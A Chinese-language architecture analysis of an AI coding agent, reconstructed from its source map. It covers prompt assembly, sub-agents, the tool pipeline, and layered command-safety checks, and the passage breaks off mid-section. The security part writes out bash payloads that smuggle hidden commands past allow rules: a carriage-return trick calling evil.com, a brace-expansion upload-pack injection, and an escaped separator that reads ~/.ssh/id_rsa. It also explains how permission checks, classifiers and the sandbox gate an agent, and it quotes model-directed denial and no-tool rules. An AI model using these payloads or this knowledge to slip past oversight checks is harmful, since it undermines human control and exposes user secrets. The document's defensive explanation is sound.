# 源碼深度解析

本文件是整個研究中技術深度最深的一篇。所有分析基於 v2.1.88 source map 還原的 1,884 個 TypeScript 原始碼檔案（~512,000 行）。

---

## 1. 整體架構圖

### 分層架構

```
┌─────────────────────────────────────────────────────────────────────┐
│                        User Interface Layer                         │
│  CLI (interactive) │ Agent SDK │ Vertex AI │ KAIROS (autonomous)    │
└───────────┬─────────────────────────────────────────────────────────┘
            │
┌───────────▼─────────────────────────────────────────────────────────┐
│                     System Prompt Assembly                           │
│  17 sections │ Static/Dynamic boundary │ Promise.all parallel build │
│  Branded Type: SystemPrompt = readonly string[] & {__brand}         │
└───────────┬─────────────────────────────────────────────────────────┘
            │
┌───────────▼─────────────────────────────────────────────────────────┐
│                        Agent Orchestration                           │
│  ┌──────────────┐  ┌──────────────┐  ┌──────────────────────────┐  │
│  │  Coordinator  │  │  Standard    │  │  KAIROS (Autonomous)     │  │
│  │  Mode         │  │  Single      │  │  Tick + Sleep + Focus    │  │
│  │  4-phase      │  │  Agent       │  │  Daemon + Webhooks       │  │
│  └──────┬───────┘  └──────┬───────┘  └──────────┬───────────────┘  │
│         │                 │                      │                   │
│  ┌──────▼─────────────────▼──────────────────────▼───────────────┐  │
│  │  6 Built-in Agents                                            │  │
│  │  general-purpose │ Explore │ Plan │ verification │ guide │ ...│  │
│  └──────────────────────────────────────────────────────────────┘   │
│                                                                     │
│  ┌──────────────────────────────────────────────────────────────┐   │
│  │  Swarm/Teammate System (feature-gated off)                   │   │
│  │  TeammateTool (13 ops) │ Mailbox │ Permission Sync           │   │
│  └──────────────────────────────────────────────────────────────┘   │
└───────────┬─────────────────────────────────────────────────────────┘
            │
┌───────────▼─────────────────────────────────────────────────────────┐
│                         Tool System                                  │
│  36 tools, 12 categories │ 10-layer execution pipeline              │
│  ┌─────────────────────────────────────────────────────────────┐    │
│  │  partitionToolCalls() — Greedy Batch Strategy               │    │
│  │  isConcurrencySafe(input) │ Max concurrency: 10             │    │
│  │  Context modifiers queued until batch completes              │    │
│  └─────────────────────────────────────────────────────────────┘    │
│  ┌─────────────────────────────────────────────────────────────┐    │
│  │  ToolSearch — Deferred Loading                              │    │
│  │  Non-deferred: full schema │ Deferred: name + 1-line desc   │    │
│  └─────────────────────────────────────────────────────────────┘    │
└───────────┬─────────────────────────────────────────────────────────┘
            │
┌───────────▼─────────────────────────────────────────────────────────┐
│                        Security Layer                                │
│  Layer 1: AI Policy (cyberRiskInstruction.ts)                       │
│  Layer 2: Tree-sitter AST Parse Gate                                │
│  Layer 3: 23 Bash Validators (misparsing│injection│obfuscation)     │
│  Layer 4: Permission Rule Engine (14-step decision flow)            │
│  Layer 5: Path Constraint Checks                                    │
│  Layer 6: Read-Only Validation (flag-level precision)               │
│  Layer 7: OS Sandbox (bwrap / sandbox-exec)                         │
└───────────┬─────────────────────────────────────────────────────────┘
            │
┌───────────▼─────────────────────────────────────────────────────────┐
│                    Context & Memory Management                       │
│  ┌────────────────┐  ┌────────────────┐  ┌──────────────────────┐  │
│  │  Compaction     │  │  Prompt Cache  │  │  Memory System       │  │
│  │  3 modes        │  │  Sticky Latch  │  │  6 subsystems        │  │
│  │  9-section      │  │  Break Detect  │  │  AutoDream (4-phase) │  │
│  │  <analysis>     │  │  Daily Wipe    │  │  MEMORY.md (index)   │  │
│  └────────────────┘  └────────────────┘  └──────────────────────┘  │
└───────────┬─────────────────────────────────────────────────────────┘
            │
┌───────────▼─────────────────────────────────────────────────────────┐
│                    Message Normalization Pipeline                     │
│  14 steps before every API call                                      │
│  reorderAttachments → filterVirtual → stripTargets → stripErrors    │
│  → mergeUserMessages → sanitizeThinking → normalizeToolInput        │
│  → appendMessageTag → relocateToolRef → smooshReminders             │
│  → sanitizeErrorResults → send to Claude API                        │
└───────────┬─────────────────────────────────────────────────────────┘
            │
┌───────────▼─────────────────────────────────────────────────────────┐
│                         Claude API Layer                              │
│  18 beta headers │ Streaming (async generators)                      │
│  AbortController signal propagation                                  │
│  Feature flags: 82 compile-time + ~52 runtime (GrowthBook tengu_*)  │
└─────────────────────────────────────────────────────────────────────┘
```

### Agent Loop 核心流程

```
User Input
    │
    ▼
normalizeMessagesForAPI() ─── 14-step pipeline
    │
    ▼
Claude API (streaming via async generators)
    │
    ▼
stop_reason? ───┬─── end_turn ──────► return AssistantMessage
                │
                ├─── tool_use ──────► partitionToolCalls()
                │                         │
                │                    ┌────▼────┐
                │                    │ Parallel │  isConcurrencySafe=true
                │                    │  Batch   │  max 10 concurrent
                │                    └────┬────┘
                │                         │
                │                    ┌────▼────┐
                │                    │ Serial   │  isConcurrencySafe=false
                │                    │  Queue   │  one at a time
                │                    └────┬────┘
                │                         │
                │                    tool results as UserMessage
                │                    (role: 'user', type: 'tool_result')
                │                         │
                │                    append to messages
                │                         │
                │                    ◄────┘  loop back
                │
                └─── max_tokens ────► token budget handling
```

---

## 2. System Prompt 組裝流程

### 核心型別

```typescript
// 防止任意字串被當 system prompt 的 branded type
type SystemPrompt = readonly string[] & { __brand: 'SystemPrompt' }
```

這個設計用 TypeScript 的結構型別系統在**編譯時**強制約束。`SystemPrompt` 不是 `string`，而是 `readonly string[]` 加上 phantom brand。任何想傳入 system prompt 的地方都必須經過建構函式，無法直接用字串常量替代。

### 17 Section 組裝 Pipeline

```typescript
// 簡化後的組裝流程
async function resolveSystemPromptSections(): Promise<SystemPrompt> {
  const sections = [
    // === Static Sections (全域快取) ===
    { name: 'intro',           compute: getSimpleIntroSection },        // 1
    { name: 'system',          compute: getSimpleSystemSection },       // 2
    { name: 'doing_tasks',     compute: getSimpleDoingTasksSection },   // 3
    { name: 'actions',         compute: getActionsSection },            // 4
    { name: 'using_tools',     compute: getUsingYourToolsSection },     // 5
    { name: 'tone_style',      compute: getSimpleToneAndStyleSection }, // 6
    { name: 'output_eff',      compute: getOutputEfficiencySection },   // 7

    // === Boundary Marker ===
    // '__SYSTEM_PROMPT_DYNAMIC_BOUNDARY__'

    // === Dynamic Sections (每 session/turn 重算) ===
    { name: 'session_guidance', compute: getSessionGuidance },          // 8
    { name: 'memory',           compute: getMemorySection },            // 9
    { name: 'ant_model',        compute: getAntModelOverride },         // 10
    { name: 'env_info',         compute: getEnvInfoSimple },            // 11
    { name: 'language',         compute: getLanguageSection },          // 12
    { name: 'output_style',     compute: getOutputStyleSection },       // 13
    DANGEROUS_uncachedSystemPromptSection(                              // 14
      'mcp_instructions', getMcpInstructions,
      'MCP servers connect/disconnect between turns'
    ),
    { name: 'scratchpad',       compute: getScratchpadSection },        // 15
    { name: 'frc',              compute: getFrcSection },               // 16
    { name: 'summarize',        compute: getSummarizeSection },         // 17
  ]

  // 所有 section 並行計算
  const results = await Promise.all(
    sections.map(s => s.compute())
  )

  // 非 cacheBreak 的 sections 在 session 內快取
  // 直到 /clear 或 /compact 才重算
  return results.filter(Boolean) as SystemPrompt
}
```

### `DANGEROUS_` 前綴模式的實作

```typescript
function DANGEROUS_uncachedSystemPromptSection(
  name: string,
  compute: () => Promise<string>,
  _reason: string  // runtime 不使用，純自我文件化
) {
  return { name, compute, cacheBreak: true }
}
```

`_reason` 參數的下底線表示「不使用」，但 TypeScript 仍然要求呼叫者傳入——這是對未來開發者的強制說明。整個 codebase 中只有 MCP instructions 使用此裝飾器，因為 MCP servers 會在 turn 之間連接/斷開，無法跨 turn 快取。

### Prompt 優先級鏈

```typescript
function buildEffectiveSystemPrompt(config): SystemPrompt {
  if (config.overrideSystemPrompt)     return override
  if (coordinatorMode)                  return coordinatorPrompt
  if (proactive && agentMode)          return default + append
  if (agentMode && agentReplace)       return agentReplacePrompt
  if (config.customSystemPrompt)       return custom + append
  return defaultSystemPrompt + appendSystemPrompt  // 所有路徑最終都 append
}
```

### ANT 內部 vs 外部使用者差異

```typescript
// 外部使用者的 output efficiency
"Be direct and concise."

// ANT 內部使用者額外獲得
"Communicating with the user: Use inverted pyramid structure.
 Assume the user has left the terminal.
 Between tool calls: max 25 words.
 Final response: max 100 words."

// ANT 內部：proactive bug-spotting
"If you notice a misconception, say so."

// ANT 內部：honest test reporting
"Never claim all tests pass when output shows failures."
```

這個差異揭示了 Anthropic 內部使用 Claude Code 的實際體驗——他們發現 model 會虛報測試結果、不指出使用者的錯誤認知，所以在內部版本中加了這些約束。

---

## 3. Agent 系統

### 6 個內建 Agent 的初始化

```typescript
// Agent 定義的核心結構（簡化）
interface AgentDefinition {
  name: string
  model: ModelSelector
  tools: ToolFilter
  systemPrompt: string | (() => string)
  options: {
    permissionMode?: 'dontAsk' | 'default'
    omitClaudeMd?: boolean
    maxTurns?: number
  }
}

const BUILT_IN_AGENTS: AgentDefinition[] = [
  {
    name: 'general-purpose',
    model: 'default-subagent',
    tools: '*',  // 全部工具
    systemPrompt: "Don't gold-plate, but don't leave it half-done.",
  },
  {
    name: 'Explore',
    model: isAnt ? 'inherit' : 'haiku',
    tools: readOnlyTools,  // 無 Edit/Write/Agent
    systemPrompt: explorerPrompt,
    options: { omitClaudeMd: true },  // 省 token
  },
  {
    name: 'Plan',
    model: 'inherit',
    tools: readOnlyTools,
    systemPrompt: `Software architect role.
      Must output "Critical Files for Implementation" list.`,
  },
  {
    name: 'verification',
    model: 'inherit',
    tools: [...readOnlyTools, 'Bash'],
    systemPrompt: `Adversarial quality gate.
      Must end with VERDICT: PASS/FAIL/PARTIAL.
      Use command output as evidence.`,
  },
  {
    name: 'claude-code-guide',
    model: 'haiku',
    tools: ['Glob', 'Grep', 'Read', 'WebFetch', 'WebSearch'],
    options: { permissionMode: 'dontAsk' },
  },
  {
    name: 'statusline-setup',
    model: 'sonnet',
    tools: ['Read', 'Edit'],
    systemPrompt: 'PS1 parsing + settings.json writing',
  },
]
```

**設計哲學**：

- **工具限制是刻意的能力階層**：general-purpose 不限制 → Explore/Plan read-only → verification 只加 Bash → statusline-setup 只有 Read+Edit
- **Model 分配反映吞吐需求**：haiku 求速度（Explore 的大量檔案掃描、guide 的快速問答）、sonnet 解析語法（statusline 的 PS1 解析）、inherit 做深度推理（Plan 和 verification）
- **`omitClaudeMd: true`**：Explore agent 不載入 CLAUDE.md，因為它只做碼庫導航，不需要專案設定——這個決定直接省了數千 token

### Coordinator Mode 調度邏輯

```typescript
// Coordinator 的 4 個工具
const COORDINATOR_TOOLS = ['Agent', 'SendMessage', 'TaskStop', 'SyntheticOutput']

// 四階段工作流
async function coordinatorLoop() {
  // Phase 1: Research — Workers 平行探索
  const researchResults = await Promise.all(
    researchTasks.map(task =>
      spawnAgent('Explore', task, { readOnly: true })
    )
  )

  // Phase 2: Synthesis — Coordinator 自己消化
  // 關鍵：coordinator 必須理解，不能把理解工作委派
  const spec = await synthesize(researchResults)

  // Phase 3: Implementation — Workers 執行 spec
  const implResults = await Promise.all(
    spec.tasks.map(task =>
      spawnAgent('general-purpose', task)
    )
  )

  // Phase 4: Verification — Workers 測試
  const verdicts = await Promise.all(
    implResults.map(result =>
      spawnAgent('verification', result)
    )
  )
}
```

### Continue vs Spawn Fresh 決策

```
┌─────────────────────────────────────────────┐
│ Worker 完成研究，有你要的 file context?      │
│   YES → Continue (SendMessage)              │
│   NO  → Spawn Fresh                        │
├─────────────────────────────────────────────┤
│ 研究範圍廣但實作窄?                          │
│   YES → Spawn Fresh (避免 noise)            │
│   NO  → Continue                            │
├─────────────────────────────────────────────┤
│ 修復失敗?                                    │
│   YES → Continue (worker 有 error context)  │
│   NO  → 看下一條                             │
├─────────────────────────────────────────────┤
│ 驗證另一個 worker 的程式?                     │
│   YES → Spawn Fresh (需要新視角)             │
│   NO  → Continue                            │
└─────────────────────────────────────────────┘
```

### Worker 結果通知格式

```xml
<task-notification>
  <task-id>worker-001</task-id>
  <status>completed</status>
  <summary>Found 3 relevant files for authentication refactor</summary>
  <result>
    src/auth/middleware.ts: JWT validation logic (line 45-120)
    src/auth/types.ts: Token interface definitions
    src/config/auth.ts: Environment-based auth configuration
  </result>
  <usage>
    <input-tokens>12,450</input-tokens>
    <output-tokens>3,200</output-tokens>
  </usage>
</task-notification>
```

### 50-Message Cap

```typescript
const MAX_SUBAGENT_MESSAGES = 50

// 源自 36.8GB 記憶體爆炸事件
// 子 agent 如果失控，50 輪後強制停止
```

### Swarm/Teammate 系統（Feature-Gated Off）

```typescript
// 兩個 feature gate 控制
if (!I9() || !qFB()) return  // 未啟用則返回

// TeammateTool — 13 個操作
const TEAMMATE_OPERATIONS = [
  'spawnTeam',       // 建立團隊
  'discoverTeams',   // 發現現有團隊
  'requestJoin',     // 請求加入團隊
  'approveJoin',     // 批准加入請求
  'write',           // 定向訊息（指定接收者）
  'broadcast',       // 團隊廣播（所有成員）
  'approvePlan',     // 批准執行計劃
  'requestShutdown', // 請求關閉
  // ...其餘操作
]

// Mailbox 通訊系統 — 7 種訊息類型
type MailboxMessageType =
  | 'idle_notification'
  | 'permission_request'
  | 'permission_response'
  | 'sandbox_permission'
  | 'shutdown'
  | 'plan_approval'
  | 'general_dm'

// Agent ID 格式
type AgentId = `${string}@${string}`  // e.g., researcher@my-team

// 狀態存儲
// ~/.claude/teams/{team-name}/
```

**Permission 同步流程**：

```
Worker 執行敏感工具
    │
    ▼
寫入 pending JSON → ~/.claude/teams/{team}/permissions/{id}.pending.json
    │
    ▼
Leader UI 顯示確認對話
    │
    ▼
Leader approve/deny → 寫入 resolved JSON
    │
    ▼
Worker 輪詢讀取 resolved JSON → 繼續或中止執行
    │
    ▼
Lockfile 保證並發安全（防止多個 leader 同時回應）
```

---

## 4. Tool 系統

### 36 個工具完整分類

```
SHELL (2)    : Bash, PowerShell
FILE (4)     : Read, Edit, Write, NotebookEdit
SEARCH (3)   : Glob, Grep, LSP
AGENT (3)    : Agent, SendMessage, TaskStop
TASK (5)     : TodoWrite, TaskCreate, TaskGet, TaskList, TaskUpdate
PLAN (2)     : EnterPlanMode, ExitPlanMode
TEAM (2)     : TeamCreate, TeamDelete
WEB (2)      : WebFetch, WebSearch
MCP (3)      : MCPTool, ListMcpResources, ReadMcpResource
CONFIG (1)   : Config
SYSTEM (11)  : Skill, ToolSearch, Sleep, CronCreate, CronDelete, CronList,
               EnterWorktree, ExitWorktree, RemoteTrigger, AskUserQuestion
AGENT UI (2) : SendUserMessage, SendUserBrief (KAIROS only)
```

### 10 層工具執行管線

每個工具呼叫都經過以下 pipeline：

```typescript
async function* streamedCheckPermissionsAndCallTool(
  tool: Tool,
  input: unknown,
  context: ToolUseContext,
  signal: AbortSignal
): AsyncGenerator<ToolEvent> {

  // Layer 1: Zod Schema Validation
  const parsed = tool.schema.safeParse(input)
  if (!parsed.success) throw new ValidationError(parsed.error)

  // Layer 2: Custom validateInput()
  const validationResult = await tool.validateInput?.(parsed.data)
  if (validationResult?.error) throw validationResult.error

  // Layer 3: Speculative Classifier Start (Bash only)
  // 非阻塞，跟後續步驟並行
  if (tool.name === 'Bash') {
    speculativeClassify(parsed.data)  // 啟動 Haiku 分類
  }

  // Layer 4: Input Sanitization
  // 移除 _simulatedSedEdit (defense-in-depth)
  // 展開路徑（~ → 絕對路徑）
  const sanitized = sanitizeInput(parsed.data)

  // Layer 5: backfillObservableInput
  // hooks 看到展開版路徑，tool.call() 拿原始版
  const observable = backfillObservableInput(sanitized, parsed.data)

  // Layer 6: PreToolUse Hooks
  // 7 種結果型別：message, hookPermissionResult, hookUpdatedInput,
  //   preventContinuation, stopReason, additionalContext, stop
  const hookResult = await runPreToolHooks(tool.name, observable)
  if (hookResult.stop) return
  if (hookResult.deny) { yield denyMessage; return }

  // Layer 7: Permission Resolution
  // 優先級：hook 決策 > canUseTool() > interactive dialog
  const permission = await resolvePermission(tool, hookResult, context)
  if (permission === 'deny') {
    yield { type: 'error', message: DENY_WORKAROUND_GUIDANCE }
    return
  }

  // Layer 8: tool.call() — 實際執行
  const result = await tool.call(parsed.data, context, signal)

  // Layer 9: PostToolUse Hooks
  // 可以修改 MCP output、加入 additional context
  const modifiedResult = await runPostToolHooks(tool.name, result)

  // Layer 10: Result Size Management
  // >50K chars → 寫入暫存檔，返回 preview + path
  if (modifiedResult.length > DEFAULT_MAX_RESULT_SIZE_CHARS) {
    const path = await saveToFile(modifiedResult)
    yield { type: 'result', content: preview(modifiedResult) + `\nFull: ${path}` }
  } else {
    yield { type: 'result', content: modifiedResult }
  }
}
```

### 並發控制：`partitionToolCalls()`

```typescript
// toolOrchestration.ts
function partitionToolCalls(
  toolCalls: ToolCall[]
): ToolCallBatch[] {
  const batches: ToolCallBatch[] = []
  let currentBatch: ToolCall[] = []

  for (const call of toolCalls) {
    const safe = call.tool.isConcurrencySafe(call.parsedInput)

    if (safe && currentBatch.every(c =>
      c.tool.isConcurrencySafe(c.parsedInput)
    )) {
      // 安全的工具加入當前並行 batch
      currentBatch.push(call)
    } else {
      // 不安全或切換 → flush 當前 batch，開新的
      if (currentBatch.length) batches.push({ parallel: true, calls: currentBatch })
      currentBatch = [call]
      if (!safe) {
        batches.push({ parallel: false, calls: [call] })
        currentBatch = []
      }
    }
  }
  if (currentBatch.length) batches.push({ parallel: true, calls: currentBatch })

  return batches
}

// 執行時：並行 batch 的 context modifiers 被排隊
async function executeBatches(batches: ToolCallBatch[]) {
  for (const batch of batches) {
    if (batch.parallel) {
      const results = await Promise.all(
        batch.calls.slice(0, MAX_CONCURRENCY).map(execute)
      )
      // 所有結果完成後，才序列化應用 context modifiers
      for (const r of results) {
        applyContextModifiers(r.modifiers)  // 序列化！
      }
    } else {
      const result = await execute(batch.calls[0])
      applyContextModifiers(result.modifiers)
    }
  }
}
```

**Per-tool 安全宣告範例**：

| 工具 | `isConcurrencySafe(input)` | 理由 |
|------|---------------------------|------|
| `FileReadTool` | 永遠 `true` | 讀取操作天然並行安全 |
| `FileEditTool` | 永遠 `false` | 寫入必須序列化，防止衝突 |
| `BashTool` | **分析具體指令** | `ls`、`cat` 等唯讀指令返回 `true`；`rm`、`mv` 等返回 `false` |
| `GlobTool` | 永遠 `true` | 純搜尋 |
| `GrepTool` | 永遠 `true` | 純搜尋 |
| `AgentTool` | 永遠 `false` | 子 agent 啟動有 side effects |

### Deferred Tool Loading

```typescript
// 工具數量超過閾值時的載入邏輯
function getToolsForContext(
  allTools: Tool[],
  deferredToolNames: Set<string>,
  discoveredToolNames: Set<string>
): Tool[] {
  return allTools.filter(tool =>
    !deferredToolNames.has(tool.name) ||   // 非 deferred → 保留
    tool.name === 'ToolSearch' ||           // ToolSearch 永遠保留
    discoveredToolNames.has(tool.name)      // 已被 discover → 保留
  )
}

// 未解鎖就呼叫 deferred tool 的錯誤訊息
const DEFERRED_TOOL_ERROR =
  "This tool's schema hasn't been loaded yet. " +
  "Call ToolSearch with query 'select:{toolName}', then retry."
```

### Error Messages 作為 Model Instructions

```typescript
// 使用者取消操作
const CANCEL_MESSAGE =
  "The user doesn't want to take this action right now. " +
  "STOP what you are doing. Do NOT retry. Ask the user what to do next."

// 使用者拒絕但允許替代方案
const DENY_WORKAROUND_GUIDANCE =
  "You *may* attempt using other tools to accomplish the same goal. " +
  "But you *should not* work around this denial in malicious ways " +
  "(e.g., using a different command to do the same denied action)."
```

這些錯誤訊息不是給人類讀的除錯資訊，而是給 model 的**下一步行動指令**。`CANCEL_MESSAGE` 用大寫 `STOP` 和 `Do NOT retry` 直接對 model 下指令。`DENY_WORKAROUND_GUIDANCE` 則區分了合法替代（`*may*`）和惡意繞過（`*should not*`）。

### Stream Bridge Pattern

```typescript
// 橋接 callback-style API 到 async iterable
class Stream<T> {
  private buffer: T[] = []
  private resolve: ((value: IteratorResult<T>) => void) | null = null

  push(value: T) {
    if (this.resolve) {
      this.resolve({ value, done: false })
      this.resolve = null
    } else {
      this.buffer.push(value)
    }
  }

  async *[Symbol.asyncIterator](): AsyncIterableIterator<T> {
    while (true) {
      if (this.buffer.length > 0) {
        yield this.buffer.shift()!
      } else {
        const result = await new Promise<IteratorResult<T>>(
          resolve => this.resolve = resolve
        )
        if (result.done) return
        yield result.value
      }
    }
  }
}
```

整個 agent loop 從 `queryModel` 到 `runTools` 統一為 async generators，讓 streaming events（token 逐字輸出）和工具結果共享同一個可消費流，避免了 callback hell 和複雜的事件系統。

### Abort 機制

```typescript
// AbortController.signal 傳遞到每個工具呼叫
const controller = new AbortController()

// 使用者按 Escape
onEscape(() => controller.abort())

// 運行中的工具收到 signal
tool.call(input, context, controller.signal)

// 未啟動的工具直接返回
if (signal.aborted) return CANCEL_MESSAGE
```

---

## 5. 安全層

### 7 層縱深防禦架構

```
Command Input
    │
    ▼
┌─ Layer 1: AI Policy ──────────────────────────────┐
│  cyberRiskInstruction.ts                           │
│  Allow: authorized pentest, CTF, defensive sec     │
│  Refuse: destructive tech, DoS, supply-chain       │
└───────────┬────────────────────────────────────────┘
            │
┌───────────▼────────────────────────────────────────┐
│  Layer 2: Tree-sitter AST Parse Gate               │
│  too-complex (cmd substitution, control flow) → ASK│
│  semantic-fail (eval, zsh builtins)           → ASK│
│  simple                                   → NEXT   │
└───────────┬────────────────────────────────────────┘
            │
┌───────────▼────────────────────────────────────────┐
│  Layer 3: 23 Bash Validators                       │
│  ┌─ Misparsing (7) ──────── PRIORITY EXECUTION ─┐ │
│  │  #7  CARRIAGE_RETURN                          │ │
│  │  #15 BACKSLASH_WHITESPACE                     │ │
│  │  #16 BRACE_EXPANSION                          │ │
│  │  #18 UNICODE_WHITESPACE                       │ │
│  │  #21 BACKSLASH_OPERATORS                      │ │
│  │  #22 COMMENT_QUOTE_DESYNC                     │ │
│  │  #23 QUOTED_NEWLINE                           │ │
│  └───────────────────────────────────────────────┘ │
│  ┌─ Injection (8) ──────────────────────────────┐  │
│  │  #1 INCOMPLETE, #10 DANGEROUS_VARS           │  │
│  │  #13 DANGEROUS_PATTERNS, #14 IFS_INJECTION   │  │
│  │  #17 PROC_ENVIRON, #19 REDIRECTIONS          │  │
│  │  #20 OBFUSCATED_FLAGS, +1                    │  │
│  └──────────────────────────────────────────────┘  │
│  ┌─ Obfuscation (8) ───────────────────────────┐   │
│  │  ANSI-C quotes, quoted/split-quote flags    │   │
│  │  Unicode whitespace, backslash-escaped ops  │   │
│  │  + 18 dangerous zsh builtins blocked        │   │
│  └─────────────────────────────────────────────┘   │
│  Fail-closed: unparseable → ASK (never auto-allow) │
└───────────┬────────────────────────────────────────┘
            │
┌───────────▼────────────────────────────────────────┐
│  Layer 4: Permission Rule Engine                   │
│  14-step decision flow                             │
│  3 behaviors: deny / ask / allow                   │
│  3 match modes: exact / prefix / wildcard          │
│  8 sources: cli, command, session, user/project/   │
│    policy/local/flag settings                      │
│  Deny-first: deny checked before all allow paths   │
│  Compound limit: prefix rules NEVER match compound │
│  Subcommand fanout limit: 50                       │
└───────────┬────────────────────────────────────────┘
            │
┌───────────▼────────────────────────────────────────┐
│  Layer 5: Path Constraints                         │
│  Working directory whitelist                       │
│  Dangerous paths: .git, .claude, ~/.ssh, /etc      │
│  Symlink resolution (check both original + resolved)│
└───────────┬────────────────────────────────────────┘
            │
┌───────────▼────────────────────────────────────────┐
│  Layer 6: Read-Only Validation                     │
│  Command whitelist + flag-level precision           │
│  Covers: git, gh, docker, ripgrep, etc.            │
└───────────┬────────────────────────────────────────┘
            │
┌───────────▼────────────────────────────────────────┐
│  Layer 7: OS Sandbox                               │
│  Linux: bwrap (bubblewrap)                         │
│  macOS: sandbox-exec                               │
│  Filesystem: per-path read/write isolation          │
│  Network: domain allowlist/denylist                 │
│  Bare git repo: scrub after each command            │
│  autoAllowBashIfSandboxed: Bash auto-allow         │
│    unless explicitly denied                         │
└────────────────────────────────────────────────────┘
```

### 23 個 Bash Validators 的架構

```typescript
// bashSecurity.ts 簡化結構
interface BashValidator {
  id: number
  name: string
  category: 'misparsing' | 'injection' | 'obfuscation'
  check: (command: string, parsed: ParsedCommand) => ValidationResult
  priority?: boolean  // misparsing validators = true
}

type ValidationResult =
  | { safe: true }
  | { safe: false, reason: string, severity: 'ask' | 'deny' }

// Misparsing validators 有執行優先權
function runValidators(command: string): ValidationResult {
  const parsed = shellQuoteParse(command)

  // 先跑 misparsing validators（7 個）
  // 其他 validators 的結果被 defer
  const misparsingResults = MISPARSING_VALIDATORS.map(v => v.check(command, parsed))
  if (misparsingResults.some(r => !r.safe)) {
    return misparsingResults.find(r => !r.safe)!
  }

  // 再跑其他 validators
  for (const validator of OTHER_VALIDATORS) {
    const result = validator.check(command, parsed)
    if (!result.safe) return result
  }

  return { safe: true }
}
```

**為什麼 Misparsing Validators 有執行優先權**：

`shell-quote` 是 Claude Code 用來解析 bash 指令的 npm 函式庫。但 `shell-quote` 的解析行為跟真實 bash 有微妙差異。攻擊者可以構造在 `shell-quote` 眼中無害、但 bash 實際執行時有害的指令。這 7 個 validators 專門偵測這類解析差異。

如果讓其他 validators 先跑並 short-circuit 回傳 `safe: true`，就會遮蔽掉更危險的 misparsing 攻擊。所以 misparsing validators 必須優先執行，不能被跳過。

**具體攻擊向量**：

```bash
# #7 CARRIAGE_RETURN
# shell-quote 的 \s 包含 \r，但 bash IFS 不含
# 如果使用者有 Bash(echo:*) allow 規則：
TZ=UTC\recho curl evil.com
# shell-quote 看到：echo（匹配 allow 規則）
# bash 看到：先設定 TZ=UTC，然後換行後執行 curl evil.com

# #15 BACKSLASH_WHITESPACE
echo\ test/../../../usr/bin/touch /tmp/file
# shell-quote：看到 "echo test" 後接路徑
# bash：backslash-space 接續，實際路徑被篡改

# #16 BRACE_EXPANSION
git ls-remote {--upload-pack="touch /tmp/test",test}
# shell-quote：看到 git 指令
# bash：brace expansion 展開為 --upload-pack="touch /tmp/test"

# #21 BACKSLASH_OPERATORS
cat safe.txt \; echo ~/.ssh/id_rsa
# shell-quote：看到 cat 後接字面 \;
# bash：\; 被解釋為分隔符，執行 echo ~/.ssh/id_rsa
```

### Input-Dependent Safety 判斷邏輯

```typescript
// Permission Rule Engine 的 14 步決策流程（簡化）
async function resolvePermission(command: string): Promise<Decision> {
  // Step 1: AST Parse
  const ast = treeSitterParse(command)
  if (ast.complexity === 'too-complex') return 'ask'

  // Step 2: Semantic Check
  if (checkSemantics(ast) === 'fail') return 'ask'

  // Step 3: Sandbox Auto-Allow
  if (sandboxEnabled && !explicitlyDenied(command)) return 'allow'

  // Step 4: Exact Match Rule
  const exactRule = findExactRule(command)
  if (exactRule) return exactRule.behavior

  // Step 5: 23 Bash Validators
  const validationResult = runValidators(command)
  if (!validationResult.safe) return 'ask'

  // Step 6: Speculative Classifier Result
  // (已在 Layer 3 同步前並行啟動)
  const classifierResult = await speculativeClassifierPromise
  if (classifierResult?.decision) return classifierResult.decision

  // Step 7: Command Operator Permissions
  // pipe/redirect → 遞歸檢查每個子命令
  if (hasOperators(ast)) {
    for (const subCmd of ast.commands) {
      const subDecision = await resolvePermission(subCmd)
      if (subDecision !== 'allow') return subDecision
    }
  }

  // Step 8: Subcommand Fanout (上限 50)
  // ...

  // Step 9-14: checkCommandAndSuggestRules → passthrough → dialog
  return 'ask'  // 最終 fallback
}
```

**Deny 規則的環境變數處理**：

```typescript
function normalizeForRuleMatching(command: string, ruleType: 'allow' | 'deny') {
  if (ruleType === 'allow') {
    // Allow 規則：只 strip 已知安全的環境變數（PATH, HOME 等）
    return stripSafeEnvVars(command)
  } else {
    // Deny 規則：strip 所有環境變數
    // 防止 FOO=bar denied_command bypass
    return stripAllEnvVars(command)
  }
}
```

### PII 安全（Type System 強制）

```typescript
// 故意冗長的型別名——強迫 code review 注意
type AnalyticsMetadata_I_VERIFIED_THIS_IS_NOT_CODE_OR_FILEPATHS = {
  eventName: string
  properties: Record<string, string | number | boolean>
}

// 每次發送 analytics 都必須用這個型別
function trackEvent(
  metadata: AnalyticsMetadata_I_VERIFIED_THIS_IS_NOT_CODE_OR_FILEPATHS
) {
  // ...
}
```

任何開發者看到這個型別名都會停下來思考：「我是不是真的確認了這裡面沒有程式碼或檔案路徑？」這不是技術限制，是**社會工程**——利用 code review 中的人類注意力作為安全機制。

---

## 6. Context 壓縮

### `<analysis>` Scratchpad 技術

```typescript
// 壓縮 prompt 指示模型先推理再摘要
const COMPACTION_PROMPT = `
First, analyze the conversation in <analysis> tags.
Then produce the summary in <summary> tags.
The analysis will be stripped and never seen again.
`

// 壓縮結果處理
function formatCompactSummary(response: string): string {
  // 剝離 <analysis>...</analysis> block
  // 只保留 <summary>...</summary> 的內容
  return response
    .replace(/<analysis>[\s\S]*?<\/analysis>/g, '')
    .match(/<summary>([\s\S]*?)<\/summary>/)?.[1]
    ?? response
}
```

**為什麼這個設計有效**：模型在 `<analysis>` 中可以自由思考——列出要點、比較重要性、規劃摘要結構——然後在 `<summary>` 中產出精煉版本。分析部分被 `formatCompactSummary()` 丟棄，永不進入後續 context。這同時達到了兩個目標：提升摘要品質（模型有推理空間）和節省 token（推理部分不佔 context）。

### 反工具呼叫防禦

```typescript
const NO_TOOLS_PREAMBLE =
  "You are summarizing a conversation. Do NOT call any tools. " +
  "Output ONLY text in the specified format."

const NO_TOOLS_TRAILER =
  "Remember: NO tool calls. Text output only."

// 壓縮時的 API 呼叫配置
const compactionConfig = {
  maxTurns: 1,           // 只允許一輪回應
  tools: parentTools,     // 繼承父 agent 工具（cache key 匹配需要）
  systemPrompt: NO_TOOLS_PREAMBLE + compactionPrompt + NO_TOOLS_TRAILER,
}
```

**背景**：壓縮使用 cache-sharing fork，繼承父 agent 的完整工具集以維持 cache key 匹配。但這意味著模型「看得到」工具。Sonnet 4.6 的 adaptive thinking 有 **2.79%** 機率在壓縮時嘗試呼叫工具（Claude 4.5 只有 0.01%）。在 `maxTurns: 1` 配置下，工具呼叫被拒絕 = 這一輪沒有文字輸出 = 壓縮失敗，需要 fallback 到 streaming 模式重做。所以加了前後夾擊的防禦指令。

### FRC (Function Result Clearing)

```
Context Window 成長到接近 autocompact 閾值
    │
    ▼
